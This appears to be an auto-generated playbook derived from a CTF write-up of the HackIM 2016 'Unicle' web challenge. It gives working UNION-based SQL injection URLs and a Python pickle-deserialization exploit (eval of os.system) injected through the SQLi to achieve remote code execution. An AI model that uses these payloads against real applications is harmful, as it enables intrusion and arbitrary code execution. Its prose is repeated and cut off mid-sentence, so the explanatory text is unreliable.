# Unicle (Web, 200pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-562386BA907C03AA`
> Repository: bl4de/ctf
> Original path: 2016/HackIM_2016/Unicle_Web200/Unicle_Web200_writeup.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/HackIM_2016/Unicle_Web200/Unicle_Web200_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016
**Difficulty:** 

## Description

I've spent a lot of time on this task, because I had no experience with web application based on used technologies - as you can see _vulnerable.py_ file (which I saved just by curiosity, how the code looks like) - there's a Flask Python framework and SQLAlchemy simple ORM for Flask. Also I've never exploit Pickle code injection vulnerability in the wild before - so I've learnt a lot while working on this task.

## Concept

I've spent a lot of time on this task, because I had no experience with web application based on used technologies - as you can see _vulnerable.py_ file (which I saved just by curiosity, how the code looks like) - there's a Flask Python framework and SQLAlchemy simple ORM for Flask. Also I've never exploit Pickle code injection vulnerability in the wild before - so I've learnt a lot while working on this task.

## Objective

Reproduce the documented solution for Unicle (Web, 200pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Phase one - SQL Injection
- Phase one - SQL Injection (command 2)
- Phase one - SQL Injection (command 3)
- Phase two - Remote Code Execution via Pickle module

## Tools

burpsuite, python, file

## Phases

### exploitation: Phase one - SQL Injection

Quick research revealed that 'cat' parameter is vulnerable to SQL Injection. Valid payload should contain standard characters used in attacks based on SQLi (like + as space, // as comment and so on). First payload I've used and was fine, looks like this one (I used four columns in _union_ statement, because displayed HTML table had four columns and I've assumed four is good number to start from :) ): After some attempts to read eg. MySQL version via _version()_ I've realized that this is not MyS

```bash
http://{target_ip}/?cat=2%2b1+and+1=1+union+select+1,2,3,4/**/
```

**Expected:** revealed that 'cat' parameter is vulnerable to SQL Injection.

### exploitation: Phase one - SQL Injection (command 2)

Quick research revealed that 'cat' parameter is vulnerable to SQL Injection. Valid payload should contain standard characters used in attacks based on SQLi (like + as space, // as comment and so on). First payload I've used and was fine, looks like this one (I used four columns in _union_ statement, because displayed HTML table had four columns and I've assumed four is good number to start from :) ): After some attempts to read eg. MySQL version via _version()_ I've realized that this is not MyS

```bash
http://{target_ip}/?cat=2+union+select+1,2,%22aaa%22,4/**/
```

**Expected:** revealed that 'cat' parameter is vulnerable to SQL Injection.

### exploitation: Phase one - SQL Injection (command 3)

Quick research revealed that 'cat' parameter is vulnerable to SQL Injection. Valid payload should contain standard characters used in attacks based on SQLi (like + as space, // as comment and so on). First payload I've used and was fine, looks like this one (I used four columns in _union_ statement, because displayed HTML table had four columns and I've assumed four is good number to start from :) ): After some attempts to read eg. MySQL version via _version()_ I've realized that this is not MyS

```bash
http://{target_ip}/?cat=2+union+select+1,2,%22Magic%20Box%22,4/**/
```

**Expected:** revealed that 'cat' parameter is vulnerable to SQL Injection.

### analysis: Phase two - Remote Code Execution via Pickle module

As I've assumed that third column contains serialized Python object, which is deserialized on the backend side, I've started to create and inject simple exploits to get some valuable response. I've used for this simple Pickle exploit generator (from Nelson Elhage's blog - https://twitter.com/nelhage - linked below): Generated exploit looks like this: To get this exploit working in injection payload, I had to use _%0A_ as a separator between every line of above output (to be sure that Pickle dese

```python
#!/usr/bin/python
import os
import cPickle
import base64

# Exploit that we want the target to unpickle
class Exploit(object):
    def __reduce__(self):
        return (eval, ("os.system('ls -l')",))

shellcode = cPickle.dumps(Exploit())
print shellcode
```

**Expected:** output (to be sure that Pickle deserializes payload in right way).

### analysis: Phase two - Remote Code Execution via Pickle module (command 2)

As I've assumed that third column contains serialized Python object, which is deserialized on the backend side, I've started to create and inject simple exploits to get some valuable response. I've used for this simple Pickle exploit generator (from Nelson Elhage's blog - https://twitter.com/nelhage - linked below): Generated exploit looks like this: To get this exploit working in injection payload, I had to use _%0A_ as a separator between every line of above output (to be sure that Pickle dese

```bash
./cpicke_exploit.py
c__builtin__
eval
p1
(S"os.system('ls -l')"
p2
tp3
Rp4
.
```

**Expected:** output (to be sure that Pickle deserializes payload in right way).

### analysis: Phase two - Remote Code Execution via Pickle module (command 3)

As I've assumed that third column contains serialized Python object, which is deserialized on the backend side, I've started to create and inject simple exploits to get some valuable response. I've used for this simple Pickle exploit generator (from Nelson Elhage's blog - https://twitter.com/nelhage - linked below): Generated exploit looks like this: To get this exploit working in injection payload, I had to use _%0A_ as a separator between every line of above output (to be sure that Pickle dese

```bash
http://{target_ip}/?cat=1+and+1=2+union+select+1,2,%22c__builtin__%0Aeval%0A%28S%27os.listdir%28%27var/www%27%29%27%0AtR.%22,4/**/
```

**Expected:** output (to be sure that Pickle deserializes payload in right way).

## Source

- Repository: `bl4de/ctf`
- Path: `2016/HackIM_2016/Unicle_Web200/Unicle_Web200_writeup.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/HackIM_2016/Unicle_Web200/Unicle_Web200_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
